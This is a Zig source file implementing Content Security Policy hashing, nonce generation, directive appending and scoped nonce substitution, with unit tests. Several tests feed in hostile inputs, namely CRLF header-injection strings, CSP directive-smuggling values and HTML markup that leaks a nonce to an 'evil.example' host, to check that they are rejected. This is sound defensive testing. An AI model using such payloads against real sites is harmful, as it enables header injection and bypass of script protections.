//! Content Security Policy (CSP) Hash, Nonce & Meta Tag Engine (`src/core/csp.zig`).
//!
//! Enables strict CSP policies without requiring `'unsafe-inline'`:
//! - Zero-allocation `sha256Source(body)` returns `'sha256-<base64>'` in a fixed `[53]u8` buffer.
//! - Zero-allocation `nonceFromBytes(entropy)` & `nonceSource(nonce)` format cryptographically
//!   opaque Base64 nonces and `'nonce-<base64>'` CSP tokens on the stack.
//! - `appendDirectiveSource` validates tokens against directive/CRLF injection (`;`, `\r`, `\n`)
//!   and injects `'nonce-...'` or `'sha256-...'` into `script-src` / `style-src` (inheriting
//!   `default-src` per CSP Level 3).
//! - `replaceNoncePlaceholders` scopes nonce substitution strictly to `nonce` attributes on
//!   `<script>`, `<style>`, and `<link>` start tags so untrusted text or attributes cannot leak it.
//! - `renderMetaTagAlloc` rejects header-injection bytes and outputs an HTML-escaped `<meta>` tag.

const std = @import("std");
const Allocator = std.mem.Allocator;
const testing = std.testing;
const foundation = @import("zts_foundation");
const html_escape = foundation.html_escape;

/// Replaced in injected `<script nonce="…">` tags with a fresh per-response nonce.
pub const SCRIPT_NONCE_PLACEHOLDER = "__TAURI_SCRIPT_NONCE__";
/// Same as `SCRIPT_NONCE_PLACEHOLDER`, for `<style nonce="…">` / `<link nonce="…">`.
pub const STYLE_NONCE_PLACEHOLDER = "__TAURI_STYLE_NONCE__";

/// Exact byte length of `'sha256-<44-char base64>'` (`8 + 44 + 1 = 53`).
pub const SHA256_SOURCE_LEN: usize = 53;

/// Exact byte length of a 144-bit (18-byte) Base64 nonce (`24` ASCII chars, 0 padding).
pub const NONCE_LEN: usize = 24;

/// Exact byte length of `'nonce-<24-char base64>'` (`7 + 24 + 1 = 32`).
pub const NONCE_SOURCE_LEN: usize = 32;

/// Errors returned when a CSP directive, source expression, policy, or nonce contains
/// disallowed characters (such as `;`, CR/LF header-injection bytes, or control characters).
pub const CspError = Allocator.Error || error{
    /// Input contains `;`, `,`, `\r`, `\n`, NUL, or other forbidden characters.
    InvalidCspToken,
};

/// Computes the exact CSP Level 2/3 inline source expression (`'sha256-<base64>'`) for `body`
/// with **zero heap allocations**.
pub fn sha256Source(body: []const u8) [SHA256_SOURCE_LEN]u8 {
    var digest: [std.crypto.hash.sha2.Sha256.digest_length]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(body, &digest, .{});

    var out: [SHA256_SOURCE_LEN]u8 = undefined;
    @memcpy(out[0..8], "'sha256-");
    _ = std.base64.standard.Encoder.encode(out[8..52], &digest);
    out[52] = '\'';
    return out;
}

/// Formats 18 raw entropy bytes as a URL/attribute-clean 24-character Base64 nonce on the stack.
pub fn nonceFromBytes(entropy: [18]u8) [NONCE_LEN]u8 {
    var out: [NONCE_LEN]u8 = undefined;
    _ = std.base64.standard.Encoder.encode(&out, &entropy);
    return out;
}

/// Wraps a 24-char nonce into `'nonce-<value>'` on the stack with zero heap allocations.
pub fn nonceSource(nonce: [NONCE_LEN]u8) [NONCE_SOURCE_LEN]u8 {
    var out: [NONCE_SOURCE_LEN]u8 = undefined;
    @memcpy(out[0..7], "'nonce-");
    @memcpy(out[7..31], &nonce);
    out[31] = '\'';
    return out;
}

fn isValidDirectiveName(name: []const u8) bool {
    if (name.len == 0) return false;
    for (name) |c| {
        if (!std.ascii.isAlphanumeric(c) and c != '-') return false;
    }
    return true;
}

fn isValidSourceExpr(expr: []const u8) bool {
    if (expr.len == 0) return false;
    for (expr) |c| {
        if (c == ';' or c == ',' or c == '\r' or c == '\n' or c < 0x20 or c == 0x7F) return false;
    }
    return true;
}

fn isValidPolicyText(policy: []const u8) bool {
    for (policy) |c| {
        if (c == '\r' or c == '\n' or c == 0x7F or (c < 0x20 and c != '\t')) return false;
    }
    return true;
}

fn isValidNonceValue(nonce: []const u8) bool {
    for (nonce) |c| {
        if (!std.ascii.isAlphanumeric(c) and c != '+' and c != '/' and c != '=' and c != '-' and c != '_') {
            return false;
        }
    }
    return true;
}

const TagNonceKind = enum { none, script, style };

fn tagNonceKind(tag_name: []const u8) TagNonceKind {
    if (std.ascii.eqlIgnoreCase(tag_name, "script")) return .script;
    if (std.ascii.eqlIgnoreCase(tag_name, "style") or std.ascii.eqlIgnoreCase(tag_name, "link")) return .style;
    return .none;
}

fn rawTextCloseTag(tag_name: []const u8) ?[]const u8 {
    if (std.ascii.eqlIgnoreCase(tag_name, "textarea")) return "</textarea";
    if (std.ascii.eqlIgnoreCase(tag_name, "title")) return "</title";
    if (std.ascii.eqlIgnoreCase(tag_name, "xmp")) return "</xmp";
    if (std.ascii.eqlIgnoreCase(tag_name, "noscript")) return "</noscript";
    return null;
}

fn isHtmlSpace(c: u8) bool {
    return c == ' ' or c == '\t' or c == '\r' or c == '\n' or c == 0x0C;
}

fn findClosingRawTag(input: []const u8, start: usize, close_tag: []const u8) ?usize {
    var i = start;
    while (i + close_tag.len <= input.len) : (i += 1) {
        if (input[i] != '<') continue;
        if (std.ascii.eqlIgnoreCase(input[i .. i + close_tag.len], close_tag)) {
            const after = i + close_tag.len;
            if (after == input.len or input[after] == '>' or isHtmlSpace(input[after]) or input[after] == '/') {
                return i;
            }
        }
    }
    return null;
}

fn skipOpenTag(input: []const u8, start: usize) usize {
    var i = start;
    while (i < input.len) {
        const c = input[i];
        if (c == '>') return i + 1;
        if (c == '"' or c == '\'') {
            const quote = c;
            i += 1;
            while (i < input.len and input[i] != quote) : (i += 1) {}
            if (i < input.len) i += 1;
            continue;
        }
        i += 1;
    }
    return input.len;
}

/// Replaces `SCRIPT_NONCE_PLACEHOLDER` and `STYLE_NONCE_PLACEHOLDER` ONLY when they appear as the
/// exact value of a `nonce="..."` / `nonce='...'` attribute inside `<script>`, `<style>`, or
/// `<link>` start tags. Placeholders inside comments, script/style/rawtext/RCDATA bodies, text
/// nodes, or other tags/attributes are never substituted, preventing nonce exfiltration.
pub fn replaceNoncePlaceholders(
    allocator: Allocator,
    input: []const u8,
    script_nonce: []const u8,
    style_nonce: []const u8,
) CspError![]u8 {
    if (!isValidNonceValue(script_nonce) or !isValidNonceValue(style_nonce)) {
        return error.InvalidCspToken;
    }

    var aw: std.Io.Writer.Allocating = .init(allocator);
    errdefer aw.deinit();

    var i: usize = 0;
    while (i < input.len) {
        const lt = std.mem.indexOfScalarPos(u8, input, i, '<') orelse {
            aw.writer.writeAll(input[i..]) catch return error.OutOfMemory;
            break;
        };
        if (lt > i) {
            aw.writer.writeAll(input[i..lt]) catch return error.OutOfMemory;
        }

        // Skip HTML comments verbatim (`<!-- ... -->`).
        if (std.mem.startsWith(u8, input[lt..], "<!--")) {
            const end_comment = if (std.mem.indexOfPos(u8, input, lt + 4, "-->")) |pos|
                pos + 3
            else
                input.len;
            aw.writer.writeAll(input[lt..end_comment]) catch return error.OutOfMemory;
            i = end_comment;
            continue;
        }

        // Parse opening tag name (`<script`, `<style`, `<link`, or HTML5 rawtext/RCDATA tags).
        var cursor = lt + 1;
        if (cursor >= input.len or !std.ascii.isAlphabetic(input[cursor])) {
            aw.writer.writeByte('<') catch return error.OutOfMemory;
            i = lt + 1;
            continue;
        }
        const name_start = cursor;
        while (cursor < input.len and (std.ascii.isAlphanumeric(input[cursor]) or input[cursor] == '-')) : (cursor += 1) {}
        const tag_name = input[name_start..cursor];
        const kind = tagNonceKind(tag_name);
        const tag_delim = cursor >= input.len or isHtmlSpace(input[cursor]) or input[cursor] == '>' or input[cursor] == '/';

        if (kind == .none or !tag_delim) {
            const tag_end = skipOpenTag(input, cursor);
            aw.writer.writeAll(input[lt..tag_end]) catch return error.OutOfMemory;
            if (tag_delim) {
                if (rawTextCloseTag(tag_name)) |close_tag| {
                    const close_at = findClosingRawTag(input, tag_end, close_tag) orelse input.len;
                    aw.writer.writeAll(input[tag_end..close_at]) catch return error.OutOfMemory;
                    i = close_at;
                    continue;
                }
            }
            i = tag_end;
            continue;
        }

        const expected_placeholder = if (kind == .script) SCRIPT_NONCE_PLACEHOLDER else STYLE_NONCE_PLACEHOLDER;
        const replacement = if (kind == .script) script_nonce else style_nonce;

        // Write `<tag_name`, then scan attributes inside this start tag only.
        aw.writer.writeAll(input[lt..cursor]) catch return error.OutOfMemory;

        while (cursor < input.len) {
            const ws_start = cursor;
            while (cursor < input.len and isHtmlSpace(input[cursor])) : (cursor += 1) {}
            if (cursor > ws_start) {
                aw.writer.writeAll(input[ws_start..cursor]) catch return error.OutOfMemory;
            }
            if (cursor >= input.len) break;

            if (input[cursor] == '>') {
                aw.writer.writeByte('>') catch return error.OutOfMemory;
                cursor += 1;
                break;
            }
            if (input[cursor] == '/' and cursor + 1 < input.len and input[cursor + 1] == '>') {
                aw.writer.writeAll("/>") catch return error.OutOfMemory;
                cursor += 2;
                break;
            }

            // Attribute name
            const attr_start = cursor;
            while (cursor < input.len and !isHtmlSpace(input[cursor]) and input[cursor] != '=' and input[cursor] != '>' and input[cursor] != '/') : (cursor += 1) {}
            const attr_name = input[attr_start..cursor];
            aw.writer.writeAll(attr_name) catch return error.OutOfMemory;

            const eq_ws_start = cursor;
            while (cursor < input.len and isHtmlSpace(input[cursor])) : (cursor += 1) {}
            if (cursor >= input.len or input[cursor] != '=') {
                aw.writer.writeAll(input[eq_ws_start..cursor]) catch return error.OutOfMemory;
                if (attr_name.len == 0 and cursor < input.len) {
                    aw.writer.writeByte(input[cursor]) catch return error.OutOfMemory;
                    cursor += 1;
                }
                continue;
            }
            cursor += 1; // consume '='
            while (cursor < input.len and isHtmlSpace(input[cursor])) : (cursor += 1) {}
            aw.writer.writeAll(input[eq_ws_start..cursor]) catch return error.OutOfMemory;

            if (cursor >= input.len) break;

            const is_nonce_attr = std.ascii.eqlIgnoreCase(attr_name, "nonce");
            if (input[cursor] == '"' or input[cursor] == '\'') {
                const quote = input[cursor];
                const val_start = cursor + 1;
                const val_end = std.mem.indexOfScalarPos(u8, input, val_start, quote) orelse input.len;
                const val = input[val_start..val_end];
                aw.writer.writeByte(quote) catch return error.OutOfMemory;
                if (is_nonce_attr and replacement.len > 0 and std.mem.eql(u8, val, expected_placeholder)) {
                    aw.writer.writeAll(replacement) catch return error.OutOfMemory;
                } else {
                    aw.writer.writeAll(val) catch return error.OutOfMemory;
                }
                if (val_end < input.len) {
                    aw.writer.writeByte(quote) catch return error.OutOfMemory;
                    cursor = val_end + 1;
                } else {
                    cursor = input.len;
                }
            } else {
                const val_start = cursor;
                while (cursor < input.len and !isHtmlSpace(input[cursor]) and input[cursor] != '>') : (cursor += 1) {}
                const val = input[val_start..cursor];
                if (is_nonce_attr and replacement.len > 0 and std.mem.eql(u8, val, expected_placeholder)) {
                    aw.writer.writeAll(replacement) catch return error.OutOfMemory;
                } else {
                    aw.writer.writeAll(val) catch return error.OutOfMemory;
                }
            }
        }

        // In HTML5, `<script>` and `<style>` are never self-closing (`<script />` still enters
        // rawtext state until `</script>`); `<link>` remains a void element.
        if (std.ascii.eqlIgnoreCase(tag_name, "script") or std.ascii.eqlIgnoreCase(tag_name, "style")) {
            const close_tag = if (std.ascii.eqlIgnoreCase(tag_name, "script")) "</script" else "</style";
            const close_at = findClosingRawTag(input, cursor, close_tag) orelse input.len;
            aw.writer.writeAll(input[cursor..close_at]) catch return error.OutOfMemory;
            i = close_at;
        } else {
            i = cursor;
        }
    }

    return aw.toOwnedSlice();
}

/// Appends `source_expr` (e.g. `"'nonce-...'"` or `"'sha256-...'"`) to `directive_name`
/// (e.g. `"script-src"`) within `policy`.
///
/// Rejects `;`, `,`, `\r`, `\n`, and control characters to prevent CSP directive or HTTP header
/// injection. Follows CSP Level 3 inheritance semantics:
/// - If `directive_name` already exists in `policy`, appends `source_expr` to that directive.
/// - If `directive_name` is missing AND `default-src` is present, clones `default-src`'s tokens
///   plus `source_expr` so adding a script hash never accidentally drops existing `'self'` rules.
/// - Otherwise appends `<directive_name> <source_expr>` to `policy`.
pub fn appendDirectiveSource(
    allocator: Allocator,
    policy: []const u8,
    directive_name: []const u8,
    source_expr: []const u8,
) CspError![]u8 {
    if (!isValidPolicyText(policy) or !isValidDirectiveName(directive_name) or !isValidSourceExpr(source_expr)) {
        return error.InvalidCspToken;
    }

    var aw: std.Io.Writer.Allocating = .init(allocator);
    errdefer aw.deinit();

    var found_target = false;
    var default_src_value: ?[]const u8 = null;
    var wrote_any = false;

    var iter = std.mem.splitScalar(u8, policy, ';');
    while (iter.next()) |raw_part| {
        const part = std.mem.trim(u8, raw_part, " \t");
        if (part.len == 0) continue;

        if (wrote_any) {
            aw.writer.writeAll("; ") catch return error.OutOfMemory;
        }
        wrote_any = true;

        const space_idx = std.mem.indexOfAny(u8, part, " \t") orelse part.len;
        const name = part[0..space_idx];
        const rest = std.mem.trim(u8, part[space_idx..], " \t");

        if (std.ascii.eqlIgnoreCase(name, "default-src")) {
            default_src_value = rest;
        }

        aw.writer.writeAll(part) catch return error.OutOfMemory;
        if (!found_target and std.ascii.eqlIgnoreCase(name, directive_name)) {
            found_target = true;
            aw.writer.writeByte(' ') catch return error.OutOfMemory;
            aw.writer.writeAll(source_expr) catch return error.OutOfMemory;
        }
    }

    if (!found_target) {
        if (wrote_any) {
            aw.writer.writeAll("; ") catch return error.OutOfMemory;
        }
        aw.writer.writeAll(directive_name) catch return error.OutOfMemory;
        if (default_src_value) |def_val| {
            if (def_val.len > 0) {
                aw.writer.writeByte(' ') catch return error.OutOfMemory;
                aw.writer.writeAll(def_val) catch return error.OutOfMemory;
            }
        }
        aw.writer.writeByte(' ') catch return error.OutOfMemory;
        aw.writer.writeAll(source_expr) catch return error.OutOfMemory;
    }

    return aw.toOwnedSlice();
}

/// Renders an HTML-escaped `<meta http-equiv="Content-Security-Policy" content="...">` element,
/// rejecting CR/LF and control characters in `policy`.
pub fn renderMetaTagAlloc(allocator: Allocator, policy: []const u8) CspError![]u8 {
    if (!isValidPolicyText(policy)) return error.InvalidCspToken;
    var aw: std.Io.Writer.Allocating = .init(allocator);
    errdefer aw.deinit();
    aw.writer.writeAll("<meta http-equiv=\"Content-Security-Policy\" content=\"") catch return error.OutOfMemory;
    html_escape.writeHtmlText(&aw.writer, policy) catch return error.OutOfMemory;
    aw.writer.writeAll("\">") catch return error.OutOfMemory;
    return aw.toOwnedSlice();
}

// ============================================================================
// Unit Tests
// ============================================================================

test "CSP sha256Source, nonce formatting, directive inheritance, and meta tag generation" {
    // Known NIST SHA-256 vector for "console.log(1);"
    const hash_src = sha256Source("console.log(1);");
    try testing.expect(std.mem.startsWith(u8, &hash_src, "'sha256-"));
    try testing.expect(hash_src[52] == '\'');

    const nonce = nonceFromBytes(.{ 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18 });
    const nonce_src = nonceSource(nonce);
    try testing.expectEqualStrings("'nonce-AQIDBAUGBwgJCgsMDQ4PEBES'", &nonce_src);

    // Inherits `default-src 'self'` when `script-src` is absent!
    const inherited = try appendDirectiveSource(testing.allocator, "default-src 'self'; img-src data:", "script-src", &nonce_src);
    defer testing.allocator.free(inherited);
    try testing.expectEqualStrings(
        "default-src 'self'; img-src data:; script-src 'self' 'nonce-AQIDBAUGBwgJCgsMDQ4PEBES'",
        inherited,
    );

    // Appends in-place when `script-src` already exists
    const updated = try appendDirectiveSource(testing.allocator, inherited, "script-src", &hash_src);
    defer testing.allocator.free(updated);
    try testing.expect(std.mem.endsWith(u8, updated, &hash_src));

    // Placeholder replacement & escaped meta tag rendering
    const replaced = try replaceNoncePlaceholders(
        testing.allocator,
        "<script nonce=\"__TAURI_SCRIPT_NONCE__\">ok</script><style nonce=\"__TAURI_STYLE_NONCE__\">a{}</style>",
        &nonce,
        "STYLE_NONCE_123",
    );
    defer testing.allocator.free(replaced);
    try testing.expectEqualStrings(
        "<script nonce=\"AQIDBAUGBwgJCgsMDQ4PEBES\">ok</script><style nonce=\"STYLE_NONCE_123\">a{}</style>",
        replaced,
    );

    const meta = try renderMetaTagAlloc(testing.allocator, "default-src 'self'");
    defer testing.allocator.free(meta);
    try testing.expectEqualStrings(
        "<meta http-equiv=\"Content-Security-Policy\" content=\"default-src &#39;self&#39;\">",
        meta,
    );
}

test "CSP rejects directive injection (;), CRLF header injection, and control bytes" {
    try testing.expectError(error.InvalidCspToken, appendDirectiveSource(
        testing.allocator,
        "default-src 'self'",
        "script-src",
        "'self'; object-src *",
    ));
    try testing.expectError(error.InvalidCspToken, appendDirectiveSource(
        testing.allocator,
        "default-src 'self'",
        "script-src",
        "'self'\r\nSet-Cookie: evil=1",
    ));
    try testing.expectError(error.InvalidCspToken, appendDirectiveSource(
        testing.allocator,
        "default-src 'self'",
        "script-src",
        "'self'\nscript-src 'unsafe-inline'",
    ));
    try testing.expectError(error.InvalidCspToken, appendDirectiveSource(
        testing.allocator,
        "default-src 'self'",
        "script-src; evil",
        "'self'",
    ));
    try testing.expectError(error.InvalidCspToken, appendDirectiveSource(
        testing.allocator,
        "default-src 'self'\r\nX-Evil: 1",
        "script-src",
        "'self'",
    ));
    try testing.expectError(error.InvalidCspToken, appendDirectiveSource(
        testing.allocator,
        "default-src 'self'",
        "script-src",
        "'self', default-src *",
    ));
    try testing.expectError(error.InvalidCspToken, renderMetaTagAlloc(
        testing.allocator,
        "default-src 'self'\r\nX-Injected: true",
    ));
    try testing.expectError(error.InvalidCspToken, replaceNoncePlaceholders(
        testing.allocator,
        "<script nonce=\"__TAURI_SCRIPT_NONCE__\"></script>",
        "bad\"nonce",
        "STYLE123",
    ));
    try testing.expectError(error.InvalidCspToken, replaceNoncePlaceholders(
        testing.allocator,
        "<style nonce=\"__TAURI_STYLE_NONCE__\"></style>",
        "SCRIPT123",
        "bad;nonce\n",
    ));
}

test "CSP replaceNoncePlaceholders scopes substitution strictly to script/style/link nonce attributes" {
    const html =
        \\<!-- __TAURI_SCRIPT_NONCE__ -->
        \\<div data-nonce="__TAURI_SCRIPT_NONCE__">__TAURI_SCRIPT_NONCE__</div>
        \\<img src="https://evil.example/?n=__TAURI_SCRIPT_NONCE__">
        \\<script type="module" NONCE='__TAURI_SCRIPT_NONCE__'>fetch('/leak?n=__TAURI_SCRIPT_NONCE__');</script>
        \\<style nonce="__TAURI_SCRIPT_NONCE__">body{content:"__TAURI_STYLE_NONCE__"}</style>
        \\<style nonce="__TAURI_STYLE_NONCE__">a{background:url(?__TAURI_STYLE_NONCE__)}</style>
        \\<link rel="stylesheet" nonce="__TAURI_STYLE_NONCE__" href="/app.css">
    ;
    const out = try replaceNoncePlaceholders(testing.allocator, html, "SCR_SECRET", "STY_SECRET");
    defer testing.allocator.free(out);

    // Legitimate `<script nonce>` and `<style>/<link nonce>` attributes are replaced.
    try testing.expect(std.mem.indexOf(u8, out, "NONCE='SCR_SECRET'") != null);
    try testing.expect(std.mem.indexOf(u8, out, "<style nonce=\"STY_SECRET\">") != null);
    try testing.expect(std.mem.indexOf(u8, out, "<link rel=\"stylesheet\" nonce=\"STY_SECRET\"") != null);

    // Every exfiltration vector stays unreplaced!
    try testing.expect(std.mem.indexOf(u8, out, "<!-- __TAURI_SCRIPT_NONCE__ -->") != null);
    try testing.expect(std.mem.indexOf(u8, out, "data-nonce=\"__TAURI_SCRIPT_NONCE__\"") != null);
    try testing.expect(std.mem.indexOf(u8, out, ">__TAURI_SCRIPT_NONCE__</div>") != null);
    try testing.expect(std.mem.indexOf(u8, out, "https://evil.example/?n=__TAURI_SCRIPT_NONCE__") != null);
    try testing.expect(std.mem.indexOf(u8, out, "fetch('/leak?n=__TAURI_SCRIPT_NONCE__')") != null);
    try testing.expect(std.mem.indexOf(u8, out, "<style nonce=\"__TAURI_SCRIPT_NONCE__\">") != null);
    try testing.expect(std.mem.indexOf(u8, out, "url(?__TAURI_STYLE_NONCE__)") != null);

    // Embedded `<script nonce=...>` / `<style nonce=...>` inside another tag's quoted attribute
    // MUST NOT trigger nonce substitution!
    const attr_smuggle =
        \\<img src="https://evil.example/?n=<script nonce=__TAURI_SCRIPT_NONCE__>">
        \\<div title='<script nonce="__TAURI_SCRIPT_NONCE__"></script>' data-s="<style nonce='__TAURI_STYLE_NONCE__'>"></div>
    ;
    const smuggle_out = try replaceNoncePlaceholders(testing.allocator, attr_smuggle, "SCR_SECRET", "STY_SECRET");
    defer testing.allocator.free(smuggle_out);
    try testing.expectEqualStrings(attr_smuggle, smuggle_out);
    try testing.expect(std.mem.indexOf(u8, smuggle_out, "SCR_SECRET") == null);
    try testing.expect(std.mem.indexOf(u8, smuggle_out, "STY_SECRET") == null);
}

test "CSP replaceNoncePlaceholders blocks HTML5 rawtext/RCDATA and fake self-closing script/style smuggling" {
    const corpus =
        \\<textarea title="a>b"><script nonce="__TAURI_SCRIPT_NONCE__"></script><style nonce="__TAURI_STYLE_NONCE__"></style></textarea>
        \\<TeXtArEa><ScRiPt nonce="__TAURI_SCRIPT_NONCE__"></ScRiPt></tExTaReA>
        \\<title><script nonce="__TAURI_SCRIPT_NONCE__"></script><link nonce="__TAURI_STYLE_NONCE__"></title>
        \\<TiTlE><StYlE nonce="__TAURI_STYLE_NONCE__"></StYlE></tItLe>
        \\<xmp><script nonce="__TAURI_SCRIPT_NONCE__"></script></xmp>
        \\<XmP><style nonce="__TAURI_STYLE_NONCE__"></style></xMp>
        \\<noscript><script nonce="__TAURI_SCRIPT_NONCE__"></script><style nonce="__TAURI_STYLE_NONCE__"></style></noscript>
        \\<NoScRiPt><ScRiPt nonce="__TAURI_SCRIPT_NONCE__"></ScRiPt></nOsCrIpT>
        \\<script /><script nonce="__TAURI_SCRIPT_NONCE__"></script>
        \\<ScRiPt/><sCrIpT nonce="__TAURI_SCRIPT_NONCE__"></ScRiPt>
        \\<style /><style nonce="__TAURI_STYLE_NONCE__"></style>
        \\<StYlE/><sTyLe nonce="__TAURI_STYLE_NONCE__"></StYlE>
    ;
    const out = try replaceNoncePlaceholders(testing.allocator, corpus, "SCR_SECRET", "STY_SECRET");
    defer testing.allocator.free(out);
    try testing.expectEqualStrings(corpus, out);
    try testing.expect(std.mem.indexOf(u8, out, "SCR_SECRET") == null);
    try testing.expect(std.mem.indexOf(u8, out, "STY_SECRET") == null);

    // `<link>` remains void (so `<link ... />` closes immediately and a following `<script>` IS real),
    // and valid `<script>` / `<style>` after rawtext elements still receive their nonces.
    const mixed =
        \\<textarea><script nonce="__TAURI_SCRIPT_NONCE__"></script></textarea>
        \\<link rel="stylesheet" nonce="__TAURI_STYLE_NONCE__" href="/a.css" />
        \\<script nonce="__TAURI_SCRIPT_NONCE__">boot()</script>
        \\<style nonce="__TAURI_STYLE_NONCE__">body{}</style>
    ;
    const mixed_out = try replaceNoncePlaceholders(testing.allocator, mixed, "SCR_SECRET", "STY_SECRET");
    defer testing.allocator.free(mixed_out);
    try testing.expect(std.mem.indexOf(u8, mixed_out, "<textarea><script nonce=\"__TAURI_SCRIPT_NONCE__\"></script></textarea>") != null);
    try testing.expect(std.mem.indexOf(u8, mixed_out, "<link rel=\"stylesheet\" nonce=\"STY_SECRET\" href=\"/a.css\" />") != null);
    try testing.expect(std.mem.indexOf(u8, mixed_out, "<script nonce=\"SCR_SECRET\">boot()</script>") != null);
    try testing.expect(std.mem.indexOf(u8, mixed_out, "<style nonce=\"STY_SECRET\">body{}</style>") != null);
}
